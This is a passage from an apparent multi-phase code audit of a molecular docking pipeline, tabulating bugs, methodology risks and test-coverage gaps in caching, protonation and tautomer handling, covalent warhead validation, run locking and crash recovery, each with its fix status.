| P1-005 [ALREADY OK — verified 2026-07-07] | Medium-High | Customer | Bugs & regressions / data integrity | **Confirmed bug.** GNINA's screening CSV merge (`virtual_screening_gnina`) wraps the old-CSV read+merge in a bare `except Exception: df = df_new` with **no logging and no backup** — any corrupt file, schema mismatch, or transient read error silently discards the customer's prior screening history for that target. Contrast with the Vina path, which logs a warning, copies to `.bak`, and preserves `.corrupt`. | Mirror the Vina path's defensive merge logic (log + backup) in the GNINA merge. | `src/docking_pro/pipeline/gnina_engine.py:355-367` vs `src/docking_pro/pipeline/docking_engine.py:886-909` | Yes |
| P1-006 [ALREADY OK — verified 2026-07-07] | Medium | Customer | Bugs & regressions | **Confirmed bug.** Covalent screening CSV merge concatenates old + new rows without de-duplicating by `ligand_name` (unlike the Vina/GNINA merge paths, which explicitly filter `df_old` to drop ligands present in `df_new`). Re-running covalent docking for an already-docked ligand produces duplicate rows in the results CSV. | Add the same `df_old = df_old[~df_old["ligand_name"].isin(df_new["ligand_name"])]` de-dup step used elsewhere. | `src/docking_pro/pipeline/covalent_engine.py:148-154` | Yes |
| P1-007 [ALREADY OK — verified 2026-07-07 — Batch 21] | Medium | Vendor | Bugs & regressions / robustness | **ALREADY OK (re-audited Batch 21) — no `shell=True`/unquoted f-string commands remain anywhere in `docking_engine.py`/`protein_prep.py`/`ligand_prep.py`; all call sites already pass argument lists. See "Batch 21" section near end of file for full evidence.** Original finding text below (historical). **Confirmed bug (by inspection).** `prepare_flexible_receptor` builds its `mk_prepare_receptor.py` command via an unquoted f-string executed with `shell=True`: `cmd = f"mk_prepare_receptor.py -i {receptor_pdb} -o {output_basename} -p {flex_flags}"`. A receptor path containing a space, or a `flex_res_list` token with shell metacharacters, breaks or can alter the command. The same unquoted-shell-string pattern recurs in `protein_prep.py` (obabel/prepare_receptor/obminimize calls) and `ligand_prep.py` (obabel fallback) — contrast with `gnina_engine.build_gnina_command` and `covalent_prep.prepare_covalent_ligand_pdbqt`, which correctly pass argument lists without `shell=True`. | Replace f-string `shell=True` commands with argument lists (as already done in gnina_engine.py/covalent_prep.py), or `shlex.quote()` interpolated values. | `docking_engine.py:241-244`; `protein_prep.py:157,174,196,206-208,214`; `ligand_prep.py:171-172` | Yes |
| P1-008 [FIXED v2026-07-07 — Tier 2 B2 / Batch 16] | High | Both | Bad science / covalent validation | **Risk/opinion.** Warhead-substructure and residue-type validation happens exclusively in `covalent_prep.prepare_covalent_ligand_for_target` (prep time). `run_covalent_vina_docking`/`virtual_screening_covalent` (dock time) accept `warhead`/`covalent_residue` purely as labels for logging/CSV columns — `warhead` is not even referenced inside `run_covalent_vina_docking`'s body at all. Neither function re-verifies that `conjugate_pdbqt` actually encodes a covalent tether before docking. Combined with the caching gap in P1-002, a stale or mis-supplied conjugate file would be docked and unconditionally labeled `docking_mode="covalent"` with no defense at the docking layer. | Add a lightweight sanity check at dock time (e.g. confirm the flex PDBQT contains the expected tether atom pattern/residue) before labeling results covalent, or at minimum assert the conjugate file's cache-key metadata matches the current receptor before docking. | `src/docking_pro/pipeline/covalent_engine.py:24-82` (esp. line 38, unused `warhead` param) | Yes |
| P1-009 [FIXED v2026-07-07 — Batch 14] | Medium-High | Customer | Bad science / transparency | **Risk/opinion.** The Meeko→ADFR→OpenBabel receptor-prep fallback ladder and the Meeko→OpenBabel ligand-prep fallback only call `logger.warning` (server-side log), never the `add_run_warning()` mechanism that surfaces warnings in the run's exported manifest/report (used correctly for the flexible-receptor rigid-fallback case). Customers get no visible indication in their results when a lower-fidelity fallback tool (e.g. OpenBabel instead of Meeko/ADFR, which may differ in atom typing, charges, and torsion-tree construction) was used for their receptor or ligand. | Call `add_run_warning(...)` (not just `logger.warning`) whenever a prep fallback tier is used, mirroring the existing flexible-receptor-fallback pattern. | `protein_prep.py:130-160` (PDBFixer→OpenBabel), `:185-216` (Meeko→ADFR→OpenBabel); `ligand_prep.py:143-179` (Meeko→OpenBabel) | Yes |
| P1-010 [ALREADY OK — verified 2026-07-07] | Medium | Vendor | Bad science | **Risk/opinion.** P2Rank-detected pockets are always boxed to a fixed `default_size=20.0` Å cube + padding regardless of the pocket's real predicted extent, whereas fpocket pockets compute an actual atom-derived bounding box (`_box_from_coords`). Large or unusually small binding sites will get a generic, potentially ill-fitting box when using P2Rank. | Derive P2Rank box size from the predicted surface/SAS point extent if available in the CSV, rather than a hardcoded constant. | `src/docking_pro/pipeline/pocket_detection.py:174,204` vs `:53-63` | Yes |
| P1-011 [FIXED v2026-07-07 — Tier 2 B12] | High | Vendor | Test coverage gap | None of the real Vina invocation paths (`_run_vina_docking_impl`, `run_vina_docking`, `_dock_worker`, `_dock_with_timeout`, `_run_vina_screening_batch_impl`) have any test asserting the arguments passed to `compute_vina_maps`/`dock`/`write_poses`. GNINA has an equivalent test (`test_build_gnina_command_includes_box_and_cnn_flags`); Vina does not. This gap is exactly why P1-003 (`force_even_voxels` inconsistency) is invisible to CI. | Add a mocked-`Vina`-class test asserting `compute_vina_maps`/`dock` call kwargs for both the single-ligand and batch-map-reuse code paths. | `src/docking_pro/pipeline/docking_engine.py:267-341,595-691`; `tests/test_docking_engine.py` | Yes |
| P1-012 [FIXED v2026-07-07 — Tier 2 B12] | Medium | Vendor | Test coverage gap | `trim_pdbqt_models` (rewrites/renumbers multi-MODEL PDBQT files delivered to customers) has no dedicated unit test with realistic `MODEL`/`ENDMDL` content. Its only exercise path, inside `test_run_gnina_docking_parses_subprocess_output`, uses a fixture file containing only the string `"MODEL"` (no `ENDMDL`), so the function hits `if not models: return` and its actual rewrite/renumber logic never runs — a real regression here (e.g. off-by-one selection) would pass CI silently. | Add a direct unit test for `trim_pdbqt_models` with a realistic multi-model fixture, asserting kept model count and correct `MODEL` renumbering. | `src/docking_pro/pipeline/docking_engine.py:105-140`; `tests/test_gnina_engine.py:55-79` | Yes |
| P1-013 [FIXED v2026-07-07 — Batch 16] | Medium-High | Vendor | Test coverage gap | `test_grid_box.py` covers only manual-override, selected-pocket, and missing-source branches of `resolve_docking_box`. The native co-crystal-ligand branch and `auto_box_from_native_ligand` itself — arguably the most scientifically load-bearing box-definition path — has zero unit test coverage (no test for coordinate extraction, no test for the "ligand not found" `ValueError`). | Add tests using a small fixture PDB with a known HETATM ligand residue, asserting computed center/size and the not-found error path. | `src/docking_pro/pipeline/grid_box.py:16-65`; `tests/test_grid_box.py` | Yes |
| P1-014 [FIXED v2026-07-07 — Tier 2 B2 / Batch 22 P3-010] | Low | Vendor | Test coverage gap | `_flex_cache_key` has no direct unit test. Combined with P1-001, the mtime-truncation caching hazard is completely invisible to the test suite. | Add a test asserting the key changes when file content changes (even within the same second) — this would currently fail and expose P1-001. | `src/docking_pro/pipeline/docking_engine.py:182-186` | Yes |
| P1-015 [FIXED v2026-07-07 — Tier 2 B12] | Medium | Vendor | Test coverage gap | `detect_pockets_fpocket`, `detect_pockets_p2rank`, and `detect_pockets` have zero test coverage of their fail-closed paths: missing binary (`RuntimeError`), non-zero subprocess return, "no pockets parsed" (`RuntimeError`), or tier-gating (`PermissionError` for p2rank on non-Pro tiers). Only the pure parsing helpers (`parse_fpocket_output`, `parse_p2rank_output`) are tested. | Add subprocess-mocked tests for each raise path (missing tool, failed run, empty result, unauthorized tier). | `src/docking_pro/pipeline/pocket_detection.py:123-277`; `tests/test_pocket_detection.py` | Yes |
| P1-016 [FIXED v2026-07-07 — Tier 2 B12] | Low-Medium | Vendor | Test coverage gap | `test_run_covalent_vina_docking_uses_flexres_only` mocks the entire `Vina` class and only asserts `set_receptor`/`set_ligand_from_file` call presence — it does not assert `compute_vina_maps`/`dock` arguments (box params, exhaustiveness, seed), so a regression in covalent box/param construction (including the P1-003 `force_even_voxels` gap) would not be caught here either. | Extend the existing test to assert `compute_vina_maps` and `dock` call kwargs. | `tests/test_covalent_engine.py:14-40`; `src/docking_pro/pipeline/covalent_engine.py:52-63` | Yes |

## Phase 1 Top Must-Fix

1. **P1-004** — Inconsistent protonated-receptor selection (`matches[-1]` vs `matches[0]`) risks docking and interaction-analysis referencing different receptor structures for the same run.
2. **P1-002** — Covalent-ligand cache key omits receptor content/mtime; stale conjugates can be silently docked and reported as valid.
3. **P1-001** — Flexible-receptor cache key uses second-resolution mtime only; stale rigid/flex PDBQT can be reused after fast receptor re-preps.
4. **P1-005** — GNINA screening CSV merge silently discards prior results on any exception, with no logging or backup, unlike the Vina path.
5. **P1-003** — `force_even_voxels` inconsistency across Vina call sites means identical inputs can yield different results depending on code path (single vs. batch vs. covalent).

## Open Questions

- Are `flex_res_list` residue tokens or receptor/ligand file paths ever populated from user-controlled input (UI/API) without prior format validation? This would elevate P1-007 from a robustness bug to a real injection/DoS risk — could not verify statically since the UI/API layer is out of this phase's scope.
- Does anything downstream (outside this phase's file set) filter `docked_pdbqt`/result rows on `success == True` before use, or could a `success=False` row's stale `docked_pdbqt` path still get consumed by reporting/PLIP code? Needs checking against the reporting/orchestrator modules (later phase).
- Is `AllChem.EmbedMultipleConfs(..., numThreads=0)` in `ligand_prep.py:107-140` guaranteed bit-for-bit deterministic for a fixed `random_seed` regardless of available CPU core count/RDKit version, as implied by the reproducibility claims in `docs/SCIENTIFIC_LIMITATIONS.md:30-32`? Could not verify without runtime experimentation across environments.
- Is `find_protonated_receptor` (protein_prep.py) or `resolve_protonated_receptor_pdb` (receptor_paths.py) actually the one used for the live docking call vs. for PLIP/visualization in the orchestrator (out of scope for this phase)? This determines the real-world blast radius of P1-004.
- Can `virtual_screening_covalent` / `conjugate_paths` ever be invoked from a caller other than the standard prep pipeline (e.g., resumed/cached runs, API replays) in a way that bypasses `covalent_prep.prepare_covalent_ligand_for_target`'s validation, making P1-008 concretely reachable rather than theoretical? Needs orchestrator-level review (later phase).
- Does the exported run manifest/PDF report actually list which receptor/ligand prep tool tier (Meeko vs ADFR vs OpenBabel) succeeded, anywhere outside of server logs? Could not verify without reviewing the reporting module (out of phase 1 scope).

Phase 2 audit of the tagged chemistry modules, limitations doc, and tests. Findings below separate **confirmed bugs** (reproducible from code), **methodology risks**, and **coverage/doc gaps**.

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P2-001 `[FIXED v2026-07-07]` | High | Both | Protonation collapse | **Confirmed bug:** `collapse_protonation_screening_results` skips sorting when `best_affinity` is absent and keeps the first row per parent (`keep="first"`), so the retained protomer may not be best-scoring. | Always sort by `best_cnn_affinity`/`best_affinity` before dedup, or raise if neither column exists. | `protonation.py:168-172` | Yes |
| P2-002 `[FIXED v2026-07-07]` | High | Both | Tautomer + GNINA | **Confirmed inconsistency:** tautomer collapse sorts only on `best_affinity`; protonation and ensemble collapse prefer `best_cnn_affinity` for GNINA. A tautomer “winner” can disagree with CNN-ranked best pose. | Mirror ensemble/protonation logic: prefer `best_cnn_affinity` when GNINA scores are present. | `tautomer_tools.py:77-78`; compare `protonation.py:174-175`, `ensemble_tools.py:19-22` | Yes |
| P2-003 `[FIXED v2026-07-07]` | High | Customer | Tautomer enumeration failure | **Confirmed silent fallback:** `expand_ligands_with_tautomers` catches `ValueError` and reuses the input SMILES with no log/run warning, unlike protonation’s warned skip path. Users can dock wrong tautomer/protonation state unknowingly. | Log a warning and call `add_run_warning()` on parse/enumeration failure, matching protonation behavior. | `tautomer_tools.py:43-48`; compare `protonation.py:138-147` | Yes |
| P2-004 `[FIXED v2026-07-07]` | High | Customer | Enantiomer / undefined stereo | **Methodology risk:** `_first_defined_isomer` assigns undefined centers via `EnumerateStereoisomers` and always takes `isomers[0]` with no seed or energy criterion. Multi-center undefined inputs get an arbitrary stereoisomer before R/S naming. | Require explicit stereo in SMILES, or enumerate all isomers (as `enumerate_undefined_stereoisomers` does) instead of picking index 0. | `enantiomer_tools.py:99-112`, `154-155` | Yes |
| P2-005 [FIXED v2026-07-07 — Tier 2 B3] | Medium | Customer | Protonation failure | **Confirmed silent fallback:** `apply_dimorphite_dominant` returns the input SMILES on missing sites, failed `set_protonation_charge`, empty molecules, or MolToSmiles errors—mostly at debug level only (`protonation.py:64-69`). Docking may proceed at wrong charge state. | Emit user-visible run warnings when dominant protonation falls back to input SMILES. | `protonation.py:38-39`, `63-80` | Yes |
| P2-006 `[ALREADY OK — verified 2026-07-09]` | Medium | Both | Protonation enumeration | **Methodology risk:** `apply_dimorphite` truncates to `max_states` (default 2) after Dimorphite enumeration with no warning if more protomers exist at the chosen pH. Minor but real species can be dropped before docking. | Log when variants exceed `max_states`, or document/limit the cap in `SCIENTIFIC_LIMITATIONS.md`. | `protonation.py:102-118`; `docs/SCIENTIFIC_LIMITATIONS.md:14-15`, `:46` | Yes |
| P2-007 `[FIXED v2026-07-09 — Batch 25]` | Medium | Customer | Tautomer enumeration | **Methodology risk:** `enumerate_tautomers` keeps the first `max_tautomers` from RDKit enumeration order, not by relative energy/population. Low-energy tautomers can be omitted when the cap is hit. | Document cap/order behavior; optionally rank tautomers or warn when truncated. | `tautomer_tools.py:19-30` | Yes |
| P2-008 [FIXED v2026-07-07 — Tier 2 B13] | Medium | Customer | Ensemble scoring | **Methodology gap:** ensemble results collapse to **best-of-N** per ligand by default (`scoring="best"`), with optional `worst`; spread metadata is computed but **not disclosed** in `SCIENTIFIC_LIMITATIONS.md`. Users may treat the reported score as consensus rather than optimistic frame selection. | Add ensemble collapse policy (best-of-N, optional worst, spread columns) to `SCIENTIFIC_LIMITATIONS.md` and verify UI/export copy in Phase UI. | `ensemble_tools.py:8-49`; `docs/SCIENTIFIC_LIMITATIONS.md` (no ensemble section) | Yes |
| P2-009 [FIXED v2026-07-07 — Tier 2 B13] | Medium | Customer | Tautomer scoring | **Documentation gap:** tautomer variants are docked then collapsed to the best-scoring tautomer (`collapse_tautomer_screening_results`), parallel to protonation collapse documented at line 46, but **tautomer collapse is not documented**. | Add a tautomer bullet to `SCIENTIFIC_LIMITATIONS.md` mirroring the protonation collapse disclaimer. | `tautomer_tools.py:69-81`; `docs/SCIENTIFIC_LIMITATIONS.md:15`, `:46` | No |
| P2-010 [FIXED v2026-07-07 — Tier 2 B13] | Medium | Both | pH assumption | **Partial consistency:** docs state protonation at **pH 7.4** with Dimorphite heuristics (`SCIENTIFIC_LIMITATIONS.md:14`), matching code defaults (`pH: float = 7.4`). Code accepts arbitrary `pH`, but docs do not say whether workflow/UI can override 7.4. | Document whether pH is fixed or configurable; align UI labels if configurable. | `protonation.py:22`, `:87`, `:124`; `docs/SCIENTIFIC_LIMITATIONS.md:14` | No |
| P2-011 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Enantiomer naming | **Methodology risk:** for multi-chiral inputs, `_R`/`_S` suffixes follow CIP on the **lowest-index** center only; a warning is appended (`warnings`) but both enantiomers encode **all** center assignments from the chosen parent isomer. Users may misread suffixes as single-center labels. | Surface the multi-center warning in UI/exports and show full CIP labels (`format_stereocenters`) prominently. | `enantiomer_tools.py:148-152`, `28-32` | Yes |
| P2-012 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Enantiomer SMILES→3D | **Coverage gap in tagged scope:** `enantiomer_tools` preserves chirality in canonical SMILES (`isomericSmiles=True`, `canonicalize_ligand_smiles:45-52`), but tagged tests never verify stereo retention or 3D embedding for chiral inputs. `test_scientific_edge_cases.py` covers salts/flex chains only. Chirality loss in downstream prep cannot be ruled out from Phase 2 files alone. | Add tagged tests: chiral SMILES round-trip through `canonicalize_ligand_smiles`; flag 3D stereo preservation for Phase covering `ligand_prep.py`. | `enantiomer_tools.py:45-52`; `tests/test_enantiomer_tools.py`; `tests/test_scientific_edge_cases.py:27-74` | Yes |
| P2-013 [FIXED v2026-07-07 — Batch 16] | Medium | Customer | Warhead presets | **Methodology risk:** `build_conjugate_smiles` always uses `products[0][0]` from `RunReactants` with no sanitization check beyond first product. Alternative regio/stereo products are ignored. | Validate all products, pick the intended connectivity, or error when multiple distinct products form. | `warhead_presets.py:100-107` | Yes |
| P2-014 [FIXED v2026-07-07 — Batch 16] | Medium | Customer | Warhead SMARTS | **False-positive risk (not overlap):** acrylamide `C=CC(=O)N` and chloroacetamide `ClCC(=O)N` are distinct and non-overlapping, but acrylamide SMARTS matches any α,β-unsaturated primary/secondary amide Michael acceptor—not only drug-design “warheads.” Incidental acrylamide linkers can pass preset validation. | Tighten SMARTS (e.g., require terminal/unsubstituted acrylamide) or require explicit warhead atom map/user confirmation on match. | `warhead_presets.py:31-32`, `44`, `95-98` | Yes |
| P2-015 [FIXED v2026-07-07 — Batch 16] | Low | Customer | Warhead presets | **Coverage gap:** chloroacetamide preset, `list_warhead_presets`, custom `resolve_tether_options`, and non-CYS residue rejection are untested in tagged tests. | Add tests for chloroacetamide conjugate build, custom tether overrides, and residue-type validation errors. | `warhead_presets.py:40-52`, `65-67`, `110-124`; `tests/test_warhead_presets.py` | Yes |
| P2-016 `[ALREADY OK — verified 2026-07-09]` | Low | Both | SA score | **No tagged tests** for `calculate_sa_score` or `ertl_sascorer.calculateScore`. Invalid SMILES and broad `except Exception: return None` (`sascorer.py:18-19`) are unverified. | Add unit tests for known easy/hard SMILES, invalid input → `None`, and score range 1–10. | `sascorer.py:10-19`; `sa_score/ertl_sascorer.py:51-118` | Yes |
| P2-017 `[FIXED v2026-07-09 — Batch 26]` | Low | Customer | SA / ADMET labeling | **Docs vs export risk:** `SCIENTIFIC_LIMITATIONS.md:19` correctly lists **SA** among rule-based triage filters (not validated synthesis prediction). Tagged chemistry code has no field-level “heuristic” label; `calculate_sa_score` docstring only states scale direction. **UI phase:** verify exports/charts do not imply validated synthetic feasibility. | Ensure export column headers/tooltips say “SA heuristic (Ertl)” consistent with limitations doc. | `sascorer.py:10-11`; `docs/SCIENTIFIC_LIMITATIONS.md:19-21` | No |
| P2-018 `[FIXED v2026-07-09 — Batch 26]` | Low | Both | VS metrics | **Coverage gap:** `roc_auc` all-positive/all-negative → `nan` (`vs_metrics.py:16-17`) and `enrichment_factor` zero-actives → `nan` (`:36-37`) are untested; default EF fraction 0.01 never tested (test uses 0.4). | Add edge-case tests for NaN returns and default 1% EF behavior. | `vs_metrics.py:8-38`; `tests/test_vs_metrics.py` | Yes |
| P2-019 `[ALREADY OK — verified 2026-07-09]` | Low | Vendor | Protonation tests | **Coverage gap (tagged tests):** `collapse_protonation_screening_results`, `base_ligand_id_from_protonation`, and protonation failure fallback paths are **not** covered in tagged test files (only in untagged `test_audit_regressions.py`). | Move/add collapse and fallback tests to `tests/test_protonation.py`. | `protonation.py:158-180`; `tests/test_protonation.py` | Yes |
| P2-020 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Enantiomer helpers | **Zero tagged-test coverage:** `format_stereocenters`, `count_chiral_centers`, meso/achiral error paths, and multi-center `warnings` on `generate_rs_enantiomer_pair`. | Add targeted unit tests for helper formatting, counts, and error/warning branches. | `enantiomer_tools.py:28-42`, `143-157`; `tests/test_enantiomer_tools.py` | Yes |
| P2-021 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Ensemble collapse | **Zero tagged-test coverage:** `scoring="worst"` branch and GNINA `best_cnn_affinity` sort path in `collapse_ensemble_screening_results`. | Add tests for worst-case collapse and GNINA column preference. | `ensemble_tools.py:19-44`; `tests/test_ensemble_tools.py` | Yes |
| P2-022 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Tautomer tests | **Zero tagged-test coverage:** invalid-SMILES `ValueError` in `enumerate_tautomers` and silent expand fallback behavior. | Add tests asserting raise on bad SMILES and warning/fallback semantics on expand failure. | `tautomer_tools.py:16-17`, `43-48`; `tests/test_tautomer_tools.py` | Yes |
| P2-023 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Reference constants | `reference_ligands.py` exports `WARFARIN_S_SMILES` and `WARFARIN_R_SMILES`; only S is used in tagged tests. No test asserts the pair are true enantiomers. | Add a small test that R/S constants are distinct enantiomeric SMILES. | `reference_ligands.py:3-4`; `tests/test_tautomer_tools.py`, `tests/test_enantiomer_tools.py` | Yes |

---

## Source → tagged test mapping

| Source file | Primary tagged test file(s) | Notes |
|---|---|---|
| `tautomer_tools.py` | `tests/test_tautomer_tools.py` | No failure/fallback tests |
| `protonation.py` | `tests/test_protonation.py` | Collapse/base-id untested in tagged files |
| `enantiomer_tools.py` | `tests/test_enantiomer_tools.py` | Helpers/edge paths untested |
| `ensemble_tools.py` | `tests/test_ensemble_tools.py`, `tests/test_scientific_edge_cases.py` | GNINA/worst modes untested |
| `warhead_presets.py` | `tests/test_warhead_presets.py` | Chloroacetamide/custom paths untested |
| `sascorer.py` | **None** | |
| `sa_score/ertl_sascorer.py` | **None** | |
| `vs_metrics.py` | `tests/test_vs_metrics.py` | Edge cases partial |
| `reference_ligands.py` | **None dedicated** (constants imported by other tagged tests) | |
| `docs/SCIENTIFIC_LIMITATIONS.md` | N/A | Cross-checked against chemistry behavior |

**Tagged tests with no chemistry-module primary target:** `tests/test_ensemble_io.py` (ensemble ZIP I/O), `tests/test_multi_chain_prep.py` (receptor prep)—out of Phase 2 chemistry scope but user-tagged.

### Functions with zero coverage in tagged tests

| Module | Untested (tagged scope) |
|---|---|
| `protonation.py` | `collapse_protonation_screening_results`, `base_ligand_id_from_protonation`; failure branches in `expand_ligands_with_protonation` / dominant fallback |
| `enantiomer_tools.py` | `format_stereocenters`, `count_chiral_centers`; error/warning branches of `generate_rs_enantiomer_pair` |
| `ensemble_tools.py` | `scoring="worst"`; GNINA `best_cnn_affinity` sort branch |
| `warhead_presets.py` | `list_warhead_presets`; chloroacetamide `build_conjugate_smiles`; custom `resolve_tether_options`; non-CYS rejection |
| `sascorer.py` | `calculate_sa_score` (entire function) |
| `ertl_sascorer.py` | `readFragmentScores`, `numBridgeheadsAndSpiro`, `calculateScore`, `processMols` |
| `vs_metrics.py` | NaN edge cases; default `fraction=0.01` |
| `tautomer_tools.py` | invalid SMILES error; expand silent fallback |
| `reference_ligands.py` | constants themselves (no assertion tests) |

---

## Phase 2 Top Must-Fix

1. **P2-001** — Protonation collapse without `best_affinity` can retain the wrong protomer.
2. **P2-002** — Tautomer collapse ignores GNINA CNN scores, unlike other collapse paths.
3. **P2-003** — Tautomer enumeration failures fall back silently (no run warning).
4. **P2-004** — Undefined stereochemistry resolved by arbitrary `isomers[0]`.
5. **P2-008** — Ensemble best-of-N scoring policy undocumented for customers.

---

## Open Questions

1. **Configurable pH?** Code accepts `pH` as a parameter; docs fix it at 7.4. Does the workflow/UI expose non-7.4 values?
2. **Ensemble `scoring="worst"`** — Is this option user-facing, or internal-only? If exposed, where is it explained?
3. **3D stereo path** — Phase 2 tagged files stop at SMILES-level enantiomer tools; does `ligand_prep.generate_3d_conformers` preserve `@/@@` tags for all embedding paths?
4. **UI/export labeling (Phase UI)** — Do results tables/PDFs label SA, hERG, CYP, logS as “heuristic/triage” per `SCIENTIFIC_LIMITATIONS.md:19-21`, or as predictions?
5. **Protomer/tautomer caps** — Are `max_states=2` and `max_tautomers=3` user-visible Pro-tier settings, and are truncation warnings shown anywhere?

# Phase 3 Audit: Run Orchestration, Caching, Locking & Crash Recovery

Scope: tagged files only. Chemistry/docking physics excluded.

---

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P3-001 [FIXED v2026-07-07 — Section A Batch 5 / Batch 22] | **Critical** | Both | Run lock | `acquire_lock()` is a non-exclusive JSON write with no “already held” check (`run_lock.py:43-51`). UI gates on per-tab `st.session_state["pipeline_proc"]` only (`app.py:1942,1954`), not `read_lock()`. API/batch call `run_pipeline()` with no lock (`server.py:259`, `queue_runner.py:192`). Two tabs, UI+API, or UI+batch on one station can run concurrently and corrupt shared `results/`, `pdbqt_ligands/`, CSV merges. | Use atomic exclusive lock (`fcntl.flock` or `O_EXCL` pidfile) and refuse start when held; wire API/batch through the same guard. | `run_lock.py:43-51`, `app.py:359-378,1942-1961`, `api/server.py:239-259`, `batch/queue_runner.py:192` | Yes — concurrent-start rejection + API/batch integration |
| P3-002 [ALREADY OK — verified 2026-07-07] | **Critical** | Vendor | Orchestrator | **Confirmed bug:** `pre_dock_skips` is only set when `skip_pre_dock_filter=False` (`orchestrator.py:267-274`) but always passed to `generate_summary_report()` (`orchestrator.py:669`). Batch always passes `skip_pre_dock_filter=True` (`queue_runner.py:190`), causing `NameError` on successful batch items. | Initialize `pre_dock_skips: list[str] = []` before the filter branch, or guard the summary call. | `orchestrator.py:267-274,669`, `batch/queue_runner.py:190` | Yes — `run_pipeline(..., skip_pre_dock_filter=True)` reaches summary |
| P3-003 [FIXED v2026-07-07 — Tier 2 B1 / Batch 22] | **High** | Both | Crash manifest | `begin_run_tracking()` writes `status: in_progress` (`run_manager.py:123-134`). `except`/`finally` finalize failures (`orchestrator.py:739-776`), but **`kill -9`, OOM kill, or host power-loss skip `finally`**, leaving permanent `in_progress`. `list_run_history()` flags `orphaned: true` but does not repair (`run_manager.py:258-259`). `test_orchestrator_crash_manifest.py` only covers in-process `RuntimeError`, not SIGKILL. | Add startup/orphan sweeper (dead PID + stale `in_progress` → `failed`); optionally tie lock lifecycle to manifest status. | `run_manager.py:123-134,258-259`, `orchestrator.py:753-776`, `test_orchestrator_crash_manifest.py:41-53` | Yes — simulate abrupt exit without `finally` |
| P3-004 `[FIXED v2026-07-07]` | **High** | Customer | Pharmacophore filter | **Confirmed bug:** `row_passes_hbond_filter()` does not match `A:217`-style required tokens to PLIP’s `ASP217(2.8A)` output — test asserts `["A:217"]` fails while `["ASP217"]` passes (`test_pharmacophore_filter.py:15-17`). UI/docs advertise both formats (`app.py:1372`, `results_filters.py:59`). Post-dock enforcement runs **after** docking+PLIP (`orchestrator.py:524-614`), so misconfiguration wastes full compute then drops all ligands. | Expand `_token_match_keys()` so `A:217` intersects resnum/`ASP217` keys from PLIP cells, or normalize inputs at parse time. | `pharmacophore_filter.py:36-67`, `orchestrator.py:599-614`, `test_pharmacophore_filter.py:15-17` | Yes — end-to-end with `required_hbond_residues: ["A:217"]` |
| P3-005 [FIXED v2026-07-07 — Tier 2 B2] | **High** | Customer | Cache keys | No unified docking cache key. Ligand prep cached by **name** + ADMET SMILES (`orchestrator.py:371-384`). Receptor PDBQT meta omits box/exhaustiveness/Vina version (`orchestrator.py:129-131`). Vina map reuse path keyed only by `target_name` (`docking_engine.py:631-633`). With default **`additive`** policy, CSV rows accumulate (`docking_engine.py:886`, `results_policy.py:115-117`) while poses are re-docked — stale/wrong scores possible after box/engine/tier changes. `cache_manager.py` clears by ligand name only, not parameter-aware keys. | Hash box params, exhaustiveness, scoring engine, and tier into receptor/map/result cache keys; invalidate or use `replace_run` when params change. | `orchestrator.py:129-131,371-384`, `docking_engine.py:631-633,886`, `workflow/cache_manager.py:68-124`, `workflow/results_policy.py:115-117` | Yes — box change must not reuse prior scores under additive |
| P3-006 [FIXED v2026-07-07 — Tier 2 B2 / Batch 22] | **High** | Both | Reliability | Lock survives container restart (filesystem under `rel("runs/.active_pipeline.lock")`, `paths.py:66-71`), and `clear_stale_lock()` cleans dead PIDs on refresh (`run_lock.py:120-125`). But live PID after restart can be wrong if PID reused; lock carries no run heartbeat. UI never passes `run_id` into `acquire_lock()` (`app.py:378`). | Store `run_id`+timestamp in lock; validate against `_latest_run_id` and manifest `in_progress` before trusting lock. | `run_lock.py:43-51,100-117`, `app.py:378`, `orchestrator.py:302-304` | Yes — stale lock after simulated restart |
| P3-007 [FIXED v2026-07-07 — Tier 2 B2 / Batch 22] | **Medium** | Vendor | Pre-dock filter | Pre-dock filter runs **after** protonation/tautomer expansion (`orchestrator.py:252-274`), multiplying ligands before PAINS/SA gates. Filter correctly precedes 3D prep/docking (`orchestrator.py:335-399`). Not a correctness bug; wastes RDKit work on ligands later dropped. | Run `filter_ligands_pre_dock()` on base SMILES before enumeration, or re-filter expanded names. | `orchestrator.py:252-274` | Yes — tautomer expand then filter drops enumerants |
| P3-008 [FIXED v2026-07-07 — Tier 2 B11] | **Medium** | Customer | Duplicate ligands | `find_duplicate_smiles()` is UI-warning only (`app.py:1777-1779`); orchestrator docks every active name independently. Duplicate canonical SMILES double-spends CPU/GPU with no dedup. | Optionally dedupe before `virtual_screening()` or block run when duplicates detected. | `workflow/duplicate_ligands.py:10-35`, `app.py:1777-1779`, `orchestrator.py:534` | Yes — duplicate SMILES should not double dock count |
| P3-009 [FIXED v2026-07-07 — Tier 2 B2 / Batch 22] | **Medium** | Customer | Complexity estimate | `estimate_run_complexity()` counts `ligands × tautomers × receptor_frames` (`complexity_estimate.py:59-61`); ignores protonation multiplier, conformers, exhaustiveness, PLIP, GNINA, flex prep. Used for UI warnings/offload toggle only (`complexity_panel.py:14-65`, `app.py:1784-1789`) — **not safety-critical**, but Academic/Enterprise thresholds can mislead on wall time. | Document as task-count proxy; extend formula or label panel “docking jobs, not wall-clock.” | `workflow/complexity_estimate.py:44-70`, `ui/components/complexity_panel.py:10-65` | Optional — wall-time sanity bound |
| P3-010 [FIXED v2026-07-07 — Tier 2 B2 / Batch 22] | **Medium** | Vendor | Cancel | `cancel.py` is in-process only (`cancel.py:12-14`); UI cancels via `os.kill` on orchestrator subprocess (`app.py:1443-1450`), not `request_cancel()`. Cooperative cancel inside Vina worker never fires from UI cancel path. Manifest updated via `mark_run_failed()` on UI cancel — good (`app.py:1450`, `run_manager.py:167-182`). | On UI cancel, also write lock release + manifest failure atomically; document that in-flight Vina jobs die with parent. | `pipeline/cancel.py:29-48`, `app.py:1443-1450`, `docking_engine.py:33-48` | Yes — cancel updates manifest even mid-target |
